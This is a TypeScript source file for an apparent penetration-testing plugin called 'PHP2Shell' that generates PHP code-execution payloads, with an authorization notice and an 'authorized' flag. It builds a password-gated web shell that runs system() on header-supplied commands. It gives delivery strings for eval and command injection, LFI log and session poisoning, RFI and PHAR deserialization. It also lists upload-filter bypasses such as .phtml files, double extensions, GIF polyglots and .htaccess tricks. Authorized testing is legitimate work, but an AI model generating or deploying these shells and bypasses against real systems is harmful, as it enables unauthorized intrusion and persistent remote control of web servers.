/**
 * payloads.ts — proof-of-concept payload generator for authorized testing.
 *
 * ──────────────────────────────────────────────────────────────────────────
 *  AUTHORIZED USE ONLY
 *  These payloads are for confirming a vulnerability on systems you own or are
 *  explicitly contracted to test. Deploying a web shell on a system without
 *  written authorization is a crime in most jurisdictions. The default output
 *  is a *benign* confirmation payload that only echoes a random nonce — prefer
 *  it. The command-capable variants exist so a report can demonstrate real
 *  impact; use them only within the agreed scope and remove artifacts after.
 * ──────────────────────────────────────────────────────────────────────────
 *
 * The generator is "PHP2Shell": given a confirmed sink category, it produces
 * the smallest payload that proves (and optionally leverages) code execution
 * through that sink.
 */

export type SinkCategory =
  | "lfi"
  | "rfi"
  | "upload"
  | "deserialization"
  | "eval-sink"
  | "command-sink";

/** What the payload should do when it lands. Ordered least→most intrusive. */
export type PayloadMode =
  | "nonce" // echo a unique marker — pure confirmation, no system interaction
  | "sysinfo" // phpinfo() / id — low-impact environment proof
  | "command"; // run a single operator-supplied command (authorized post-ex)

export interface GenerateOptions {
  category: SinkCategory;
  mode: PayloadMode;
  /** Required acknowledgement that the operator is authorized to test the target. */
  authorized: boolean;
  /** For `command` mode: the single command to run. Defaults to `id`. */
  command?: string;
  /** Parameter name the sink reads from (used to build ready-to-send examples). */
  parameter?: string;
  /** A unique marker; one is generated if omitted. */
  nonce?: string;
  /** Password gate baked into any uploaded artifact, so a stray file isn't open. */
  gate?: string;
}

export interface GeneratedPayload {
  nonce: string;
  /** The core PHP (or request fragment) to deliver. */
  payload: string;
  /** How to deliver it through the given sink category. */
  delivery: string;
  /** What a successful hit looks like, so the tester can auto-confirm. */
  successSignal: string;
  /** Alternate encodings/filenames that often bypass naive filters. */
  variants: string[];
  warnings: string[];
}

function randToken(len = 12): string {
  const alphabet = "abcdefghijklmnopqrstuvwxyz0123456789";
  let s = "";
  for (let i = 0; i < len; i++) s += alphabet[Math.floor(Math.random() * alphabet.length)];
  return s;
}

function b64(s: string): string {
  // btoa exists in the Caido JS runtime; fall back to Buffer if present.
  try {
    // eslint-disable-next-line no-undef
    return typeof btoa === "function" ? btoa(s) : Buffer.from(s, "utf8").toString("base64");
  } catch {
    return Buffer.from(s, "utf8").toString("base64");
  }
}

/**
 * Build the inner PHP expression for the requested mode.
 * `nonce` mode never touches the OS; it only proves the interpreter ran our code.
 */
function phpBody(mode: PayloadMode, nonce: string, gate: string, command: string): string {
  const open = `M_${nonce}`; // start marker
  const close = `_${nonce}M`; // end marker, so output is easy to regex
  switch (mode) {
    case "nonce":
      return `echo '${open}'.(7*6).'${close}';`;
    case "sysinfo":
      // Prints a couple of harmless environment facts between the markers.
      return `echo '${open}'; echo php_uname().' | uid='.(function_exists('posix_getuid')?posix_getuid():'n/a'); echo '${close}';`;
    case "command":
      // Password-gated single-command runner. Reads the command from a header so
      // it isn't sitting in the URL/logs, and refuses to run without the gate.
      return (
        `if(($_SERVER['HTTP_X_P2S']??'')==='${gate}'){` +
        `echo '${open}';` +
        `$c=$_SERVER['HTTP_X_P2S_CMD']??${JSON.stringify(command)};` +
        `system($c);` +
        `echo '${close}';}`
      );
  }
}

/**
 * Main entry — the "shell generation function".
 */
export function generatePayload(opts: GenerateOptions): GeneratedPayload {
  const warnings: string[] = [];
  if (!opts.authorized) {
    return {
      nonce: "",
      payload: "",
      delivery: "",
      successSignal: "",
      variants: [],
      warnings: [
        "Refused: authorization not acknowledged. Set `authorized: true` only when you " +
          "have written permission to test this target.",
      ],
    };
  }

  const nonce = opts.nonce ?? randToken();
  const gate = opts.gate ?? randToken(16);
  const command = opts.command ?? "id";
  const mode = opts.mode;
  const param = opts.parameter ?? "FILE";

  if (mode === "command") {
    warnings.push(
      "Command mode produces a live single-command runner. Keep it in scope, log every " +
        "request, and delete any uploaded artifact when finished.",
    );
  }

  const body = phpBody(mode, nonce, gate, command);
  const fullTag = `<?php ${body} ?>`;
  const successSignal = `M_${nonce}` + (mode === "nonce" ? "42" : "") + `..._${nonce}M`;

  let payload = fullTag;
  let delivery = "";
  const variants: string[] = [];

  switch (opts.category) {
    case "eval-sink": {
      // Code goes straight into eval()/assert()/preg_replace /e etc.
      payload = body; // no tags needed inside eval
      delivery =
        `The sink evaluates parameter \`${param}\` as PHP. Submit the payload as its value, ` +
        `URL-encoded:\n  ${param}=${encodeURIComponent(body)}`;
      variants.push(
        `base64 wrapper: ${param}=${encodeURIComponent(`eval(base64_decode('${b64(body)}'));`)}`,
      );
      break;
    }

    case "command-sink": {
      // The sink already runs OS commands (system/exec/...). No PHP needed.
      const cmd = mode === "command" ? command : `echo M_${nonce}42_${nonce}M`;
      payload = cmd;
      delivery =
        `The sink passes \`${param}\` to a shell. Supply the command directly:\n  ` +
        `${param}=${encodeURIComponent(cmd)}`;
      variants.push(`chained: ${param}=${encodeURIComponent(`; ${cmd} ;`)}`);
      variants.push(`backticks: ${param}=${encodeURIComponent("`" + cmd + "`")}`);
      break;
    }

    case "lfi": {
      // Turn a file read into code execution via php://filter log/wrapper tricks,
      // or read source for confirmation. Nonce mode => read source only.
      delivery =
        `LFI confirmation (read PHP source as base64, no execution):\n  ` +
        `${param}=php://filter/convert.base64-encode/resource=index.php\n\n` +
        `To escalate to execution, write \`${fullTag}\` into a file the app will include ` +
        `(log poisoning, session file, or an uploaded resource), then include that path via \`${param}\`.`;
      payload = fullTag;
      variants.push(`data wrapper (needs allow_url_include): ${param}=data://text/plain;base64,${b64(fullTag)}`);
      variants.push(`log poisoning: send \`${fullTag}\` in User-Agent, then ${param}=/var/log/apache2/access.log`);
      variants.push(`PHP session: place payload in a session var, then ${param}=/var/lib/php/sessions/sess_<ID>`);
      break;
    }

    case "rfi": {
      delivery =
        `Host \`${fullTag}\` at a URL you control, then set:\n  ` +
        `${param}=http://YOUR_HOST/p.txt\n(requires allow_url_include=On — increasingly rare).`;
      payload = fullTag;
      variants.push(`FTP/SMB variants where outbound HTTP is filtered.`);
      break;
    }

    case "upload": {
      delivery =
        `Upload the file below, then browse to its stored path to trigger it. If the server ` +
        `blocks \`.php\`, try the alternate extensions and content-type tricks in variants.`;
      payload = fullTag + "\n";
      variants.push(`filename: shell_${nonce}.phtml  (often not in the deny-list)`);
      variants.push(`filename: shell_${nonce}.php.jpg  (double extension)`);
      variants.push(`filename: shell_${nonce}.pHp  (case bypass)`);
      variants.push(`GIF polyglot: prepend "GIF89a;" before <?php to pass magic-byte checks`);
      variants.push(`.htaccess: upload \`AddType application/x-httpd-php .xyz\` then shell_${nonce}.xyz`);
      break;
    }

    case "deserialization": {
      delivery =
        `Deliver a crafted serialized object / PHAR whose gadget chain reaches a sink. The ` +
        `inner command marker is M_${nonce}...${nonce}M. Build the gadget with the app's own ` +
        `classes (e.g. via phpggc for the detected framework).`;
      payload = body;
      variants.push(`PHAR delivery: wrap the object in a .phar disguised as an image, trigger via phar:// on any file op.`);
      warnings.push("Gadget chains are framework-specific; this emits the intended command, not a universal object.");
      break;
    }
  }

  return { nonce, payload, delivery, successSignal, variants, warnings };
}

/** Detect our own success marker in a response body (for auto-confirmation). */
export function matchedSuccess(body: string, nonce: string): boolean {
  return new RegExp(`M_${nonce}[\\s\\S]{0,4096}?_${nonce}M`).test(body);
}
